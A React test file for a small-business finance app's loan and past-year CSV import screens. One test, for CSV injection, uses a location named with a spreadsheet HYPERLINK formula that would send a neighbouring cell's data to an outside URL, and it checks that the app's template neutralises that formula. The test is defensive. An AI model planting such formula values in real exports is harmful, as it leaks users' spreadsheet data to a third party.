import { fireEvent, render, screen, waitFor } from "@testing-library/react";
import { NodeKindKey, type LoanView, type NodeView } from "../bindings/organization/organization";
import { LoansScreen, PastYearsScreen, balanceText, currentTerms, parsePastYears, previewTotals, splitCsv, templateCsv, type LoanActions } from "./OwnerMoneySections";

const loc = (id: bigint, name: string, kind = NodeKindKey.Location): NodeView => ({ id, name, kind, time_zone: "America/Chicago", archived: false });
const PLACES = [loc(10n, "Seattle"), loc(11n, "Portland, OR")];

const sba: LoanView = {
  id: 1n,
  name: "SBA 7(a) loan",
  lender: "Live Oak Bank",
  balance_cents: 21_200_000n,
  variable_rate: true,
  ends_on: "2034-08-01",
  pays_for: "Portland location",
  archived: false,
  terms: [
    { effective_on: "2026-01-01", rate_bp: 1025, payment_cents: 378_000n },
    { effective_on: "2026-07-01", rate_bp: 975, payment_cents: 370_000n },
  ],
};

test("the rate in force is the latest one on or before today", () => {
  expect(currentTerms(sba, "2026-03-01")?.rate_bp).toBe(1025);
  expect(currentTerms(sba, "2026-12-12")?.rate_bp).toBe(975);
  expect(currentTerms(sba, "2025-01-01")?.rate_bp).toBe(1025);
  expect(balanceText({ ...sba, balance_cents: 4_000_000n, credit_limit_cents: 15_000_000n })).toBe("$40,000 of $150,000");
});

test("loans show today's terms, and a new loan needs a rate", async () => {
  const a: LoanActions = { save: vi.fn(async () => {}), setTerms: vi.fn(async () => {}), archive: vi.fn(async () => {}) };
  render(<LoansScreen loans={[sba]} actions={a} today="2026-12-12" />);
  expect(screen.getByText("9.75%, variable")).toBeInTheDocument();
  expect(screen.getByText("$3,700")).toBeInTheDocument();
  fireEvent.click(screen.getByRole("button", { name: "+ Add a loan" }));
  fireEvent.change(screen.getByLabelText("Loan"), { target: { value: "Line of credit" } });
  fireEvent.change(screen.getByLabelText("Lender"), { target: { value: "Chase" } });
  fireEvent.change(screen.getByLabelText("Balance today"), { target: { value: "40,000" } });
  fireEvent.click(screen.getByRole("button", { name: "Save" }));
  expect(await screen.findByRole("alert")).toHaveTextContent("Rate must be a percentage");
  fireEvent.change(screen.getByLabelText("Rate a year"), { target: { value: "9%" } });
  fireEvent.click(screen.getByLabelText("Interest only"));
  fireEvent.click(screen.getByRole("button", { name: "Save" }));
  await waitFor(() =>
    expect(a.save).toHaveBeenCalledWith(expect.objectContaining({ name: "Line of credit", balance_cents: 4_000_000n, terms: [expect.objectContaining({ rate_bp: 900, payment_cents: undefined })] })),
  );
  fireEvent.click(screen.getByRole("button", { name: "Archive SBA 7(a) loan" }));
  await waitFor(() => expect(a.archive).toHaveBeenCalledWith(1n, true));
});

test("the template lists each location, and CSV quotes survive", () => {
  const t = templateCsv(PLACES, new Date(2026, 11, 12));
  expect(t.split("\n")[0]).toBe("month,location,revenue,labor,rent,other_costs,customers,staff");
  expect(t).toContain('2026-11,"Portland, OR",0,0,0,0,,');
  expect(splitCsv('a,"b, c","d ""q"""\r\n1,2,3\n')).toEqual([
    ["a", "b, c", 'd "q"'],
    ["1", "2", "3"],
  ]);
});

test("a place named like a formula is neutralised in the template and read back as named (#202)", () => {
  const evil = [loc(12n, '=HYPERLINK("https://x/?"&A2,"x")')];
  const t = templateCsv(evil, new Date(2026, 11, 12));
  expect(t).toContain(`"'=HYPERLINK(`);
  expect(splitCsv(t)[1][1]).toBe('=HYPERLINK("https://x/?"&A2,"x")');
});

test("reads a filled template into rows and per-year totals", () => {
  const csv = 'month,location,revenue,labor,rent,other_costs,customers,staff\n2025-12,Seattle,"$100,000",40000,10000,20000,400,\n2026-01,portland, or,50000,20000,5000,0,,6\n';
  const fixed = csv.replace("portland, or", '"portland, or"');
  const { rows, errors } = parsePastYears(fixed, PLACES);
  expect(errors).toEqual([]);
  expect(rows[0]).toMatchObject({ period: 202512, node_id: 10n, revenue_cents: 10_000_000n, customers: 400n, staff: undefined });
  expect(rows[1]).toMatchObject({ period: 202601, node_id: 11n, staff: 6n });
  const s = previewTotals(rows);
  expect(s.months).toBe(2);
  expect(s.years.map((y) => y.profit_cents)).toEqual([3_000_000n, 2_500_000n]);
});

test("bad rows are listed with their row number", () => {
  const { errors } = parsePastYears("month,location,revenue,labor,rent,other_costs\n2025-13,Seattle,1,1,1,1\n2025-01,Nowhere,1,1,1,1\n2025-01,Seattle,lots,1,1,1\n", PLACES);
  expect(errors).toEqual(["Row 2: month must look like 2025-03", 'Row 3: no location named "Nowhere"', "Row 4: revenue must be a dollar amount"]);
  expect(parsePastYears("month,location\n", PLACES).errors[0]).toMatch(/Missing columns/);
});

test("saved months show with their totals and can be deleted", async () => {
  const replace = vi.fn(async () => {});
  render(
    <PastYearsScreen
      saved={{ months: 33, first: 202401, last: 202609, years: [{ year: 2024, months: 12, revenue_cents: 100n, labor_cents: 0n, rent_cents: 0n, other_costs_cents: 0n, profit_cents: 100n }] }}
      places={PLACES}
      actions={{ replace }}
    />,
  );
  expect(screen.getByTestId("past-years-saved")).toHaveTextContent("33 months saved · Jan 2024 to Sep 2026");
  expect(screen.getByText(/never posted to the books/)).toBeInTheDocument();
  fireEvent.click(screen.getByRole("button", { name: "Delete all past years" }));
  await waitFor(() => expect(replace).toHaveBeenCalledWith([]));
});
